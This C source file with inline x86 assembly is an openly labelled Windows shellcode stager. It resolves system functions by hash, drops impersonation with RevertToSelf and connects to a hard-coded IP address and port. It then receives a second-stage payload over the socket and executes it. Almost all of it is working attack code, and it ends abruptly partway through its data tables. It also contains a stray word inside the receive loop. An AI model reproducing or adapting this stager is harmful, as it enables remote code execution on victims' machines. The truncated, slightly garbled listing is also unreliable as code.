#include <stdio.h>
#include <malloc.h>
#ifdef Win32
#include <windows.h>
#endif

void
getprocaddr()
{
/*GLOBAL DEFINES*/
asm("
    .set KERNEL32HASH,0x000d4e88
    .set NUMBEROFKERNEL32FUNCTIONS,0x4
    .set VIRTUALPROTECTHASH, 0x38d13c
    .set GETPROCADDRESSHASH,0x00348bfa
    .set LOADLIBRARYAHASH, 0x000d5786
    .set GETSYSTEMDIRECTORYAHASH, 0x069bb2e6
    .set WS232HASH, 0x0003ab08
    .set NUMBEROFWS232FUNCTIONS,0x5
    .set CONNECTHASH, 0x0000677c
    .set RECVHASH, 0x00000cc0
    .set SENDHASH, 0x00000cd8
    .set WSASTARTUPHASH, 0x00039314
    .set SOCKETHASH, 0x000036a4
    .set MSVCRTHASH, 0x00037908
    .set NUMBEROFMSVCRTFUNCTIONS, 0x01
    .set FREEHASH, 0x00000c4e
    .set ADVAPI32HASH, 0x000ca608
    .set NUMBEROFADVAPI32FUNCTIONS, 0x01
    .set REVERTTOSELFHASH, 0x000dcdb4
");
/*START OF SHELLCODE*/
asm("
mainentrypoint:
    call geteip
geteip:
    pop %ebx
    movl %ebx,%esp
    subl $0x1000,%esp
    and $0xffffff00,%esp
    movl $NUMBEROFKERNEL32FUNCTIONS,%ecx
    lea KERNEL32HASHESTABLE-geteip(%ebx),%esi
    lea KERNEL32FUNCTIONSTABLE-geteip(%ebx),%edi
getkernel32functions:
    pushl (%esi)
    pushl $KERNEL32HASH
    call getfuncaddress
    movl %eax,(%edi)
    addl $4, %edi
    addl $4, %esi
    loop getkernel32functions
    movl $NUMBEROFMSVCRTFUNCTIONS,%ecx
    lea MSVCRTHASHESTABLE-geteip(%ebx),%esi
    lea MSVCRTFUNCTIONSTABLE-geteip(%ebx),%edi
getmsvcrtfunctions:
    pushl (%esi)
    pushl $MSVCRTHASH
    call getfuncaddress
    movl %eax,(%edi)
    addl $4, %edi
    addl $4, %esi
    loop getmsvcrtfunctions
    lea BUF-geteip(%ebx),%eax
    pushl %eax
    pushl $0x40
    pushl $50
    movl FREE-geteip(%ebx),%edx
    pushl %edx
    call *VIRTUALPROTECT-geteip(%ebx)
    movl FREE-geteip(%ebx),%edx
    movl $0xc3c3c3c3,(%edx)

    movl $NUMBEROFADVAPI32FUNCTIONS,%ecx
    lea ADVAPI32HASHESTABLE-geteip(%ebx),%esi
    lea ADVAPI32FUNCTIONSTABLE-geteip(%ebx),%edi
getadvapi32functions:
    pushl (%esi)
    pushl $ADVAPI32HASH
    call getfuncaddress
    movl %eax,(%edi)
    addl $4,%esi
    addl $4,%edi
    loop getadvapi32functions
    call *REVERTTOSELF-geteip(%ebx)
    pushl $2048
    lea BUF-geteip(%ebx),%eax
    pushl %eax
    call *GETSYSTEMDIRECTORYA-geteip(%ebx)
    lea BUF-geteip(%ebx),%eax
findendofsystemroot:
    cmpb $0,(%eax)
    je foundendofsystemroot
    inc %eax
    jmp findendofsystemroot
    foundendofsystemroot:
    lea WS2_32DLL-geteip(%ebx),%esi
strcpyintobuf:
    movb (%esi), %dl
    movb %dl,(%eax)
    test %dl,%dl
    jz donewithstrcpy
    inc %esi
    inc %eax
    jmp strcpyintobuf
donewithstrcpy:
    lea BUF-geteip(%ebx),%edx
    pushl %edx
    call *LOADLIBRARY-geteip(%ebx)
    movl $NUMBEROFWS232FUNCTIONS,%ecx
    lea WS232HASHESTABLE-geteip(%ebx),%esi
    lea WS232FUNCTIONSTABLE-geteip(%ebx),%edi
getws232functions:
    pushl (%esi)
    pushl $WS232HASH
    call getfuncaddress
    movl %eax,(%edi)
    addl $4, %esi
    addl $4, %edi
    loop getws232functions
    movl %esp,BUFADDR-geteip(%ebx)
    movl BUFADDR-geteip(%ebx), %eax
    pushl %eax
    pushl $0x101
    call *WSASTARTUP-geteip(%ebx)
    pushl $6
    pushl $1
    pushl $2
    call *SOCKET-geteip(%ebx)
    movl %eax,FDSPOT-geteip(%ebx)
    push $0x10
    lea SockAddrSPOT-geteip(%ebx),%esi
    pushl %esi
    pushl %eax
    call *CONNECT-geteip(%ebx)
    test %eax,%eax
    jl exitthread
    pushl $4
    call recvloop
    movl BUFADDR-geteip(%ebx),%edx
    movl (%edx),%edx
    push %edx
    call recvloop
    movl BUFADDR-geteip(%ebx),%edx
    call *%edx
");
    asm("
recvloop:
    pushl %ebp
    movl %esp,%ebp
    push %edx
    push %edi
    movl 0x8(%ebp), %edx
    movl BUFADDR-geteip(%ebx),%edi
    callrecvloop:
    pushl %edx
    pushl $0
    pushl $1
    pushl %edi
    movl FDSPOT-geteip(%ebx),%eax
    pushl %eax
    call *RECV-geteip(%ebx)
    connection
    cmp $0xffffffff,%eax
    je exitthread
    popl %edx
    sub %eax,%edx
    add %eax,%edi
    test %eax,%eax
    je donewithrecvloop
    test %edx,%edx
    je donewithrecvloop
    jmp callrecvloop
donewithrecvloop:
    pop %edi
    pop %edx
    mov %ebp, %esp
    pop %ebp
    ret $0x04
hashit:
    pushl %ebp
    movl %esp,%ebp
    push %ecx
    push %ebx
    push %edx
    xor %ecx,%ecx
    xor %ebx,%ebx
    xor %edx,%edx
    mov 8(%ebp),%eax
    hashloop:
    movb (%eax),%dl
    or $0x60,%dl
    add %edx,%ebx
    shl $1,%ebx
    addl 16(%ebp),%eax
    mov (%eax),%cl
    test %cl,%cl
    loopnz hashloop
    xor %eax,%eax
    mov 12(%ebp),%ecx
    cmp %ecx,%ebx
    jz donehash
    inc %eax
    donehash:
    pop %edx
    pop %ebx
    pop %ecx
    mov %ebp,%esp
    pop %ebp
    ret $12
exitthread:
    xor %eax,%eax
    call *%eax
SockAddrSPOT:
    .long 0x44440002
    .long 0x6501a8c0
KERNEL32HASHESTABLE:
    .long GETSYSTEMDIRECTORYAHASH
    .long VIRTUALPROTECTHASH
    .long GETPROCADDRESSHASH
    .long LOADLIBRARYAHASH
    ");

